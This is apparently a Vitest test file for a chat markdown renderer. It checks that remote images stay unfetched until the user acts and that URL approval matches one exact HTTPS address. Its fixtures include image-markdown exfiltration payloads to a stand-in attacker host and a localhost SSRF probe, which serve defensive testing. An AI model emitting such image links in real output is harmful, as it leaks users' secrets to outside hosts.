// @vitest-environment happy-dom
import { cleanup, render } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  approveRemoteChatImageUrl,
  clearApprovedRemoteChatImageUrlsForTest
} from '../../../../../../shared/native-chat/media/remote-chat-image-url'
import { NativeChatMarkdown } from '../../markdown/NativeChatMarkdown'
import { NativeChatMarkdownImageOwnerContext } from './native-chat-markdown-image-owner'
import { NativeChatImageAttachments } from './NativeChatImageAttachments'
import { resetLocalImageCacheState } from '@/components/editor/document-images/local-image-src-cache'

const OWNER = { fileLinkContext: null, runtimeContext: null, isVisible: true, sessionId: 'session' }
const DATA_GIF = 'data:image/gif;base64,R0lGODlhAQABAAAAACw='

beforeEach(() => {
  vi.stubGlobal('IntersectionObserver', undefined)
})

afterEach(() => {
  cleanup()
  resetLocalImageCacheState()
  clearApprovedRemoteChatImageUrlsForTest()
  vi.unstubAllGlobals()
  vi.restoreAllMocks()
})

describe('NativeChatMarkdown remote image gate', () => {
  it('does not auto-fetch remote https or http images until user action', () => {
    const content = [
      '![Status badge](https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE)',
      '<img src="https://raw-html.example/p.png?leak=1" alt="Raw" />',
      '![Local probe](http://127.0.0.1:9999/ssrf.png?k=secret)'
    ].join('\n\n')
    const { container } = render(
      <NativeChatMarkdownImageOwnerContext value={OWNER}>
        <NativeChatMarkdown content={content} variant="document" streaming />
      </NativeChatMarkdownImageOwnerContext>
    )

    expect(container.querySelectorAll('img')).toHaveLength(0)
    expect(container.textContent).not.toContain('TOP_SECRET_VALUE')
  })

  it('restricts an approval to the exact HTTPS URL in image references', () => {
    approveRemoteChatImageUrl('https://cdn.example/proto-rel.png')
    const { container } = render(
      <NativeChatImageAttachments
        blocks={[
          { type: 'image-ref', url: DATA_GIF, alt: 'inline.gif' },
          { type: 'image-ref', url: '//cdn.example/proto-rel.png?other=1' },
          {
            type: 'image-ref',
            path: 'HTTPS://attacker.example/from-path.png?d=secret',
            alt: 'from-path.png'
          },
          {
            type: 'image-ref',
            url: '//cdn.example/proto-rel.png',
            alt: 'proto-rel.png'
          }
        ]}
        runtimeContext={null}
        enablePreview
      />
    )
    const sources = [...container.querySelectorAll('img')].map((img) => img.getAttribute('src'))
    expect(sources).toEqual([DATA_GIF, 'https://cdn.example/proto-rel.png'])
    expect(container.textContent).not.toContain('d=secret')
  })
})
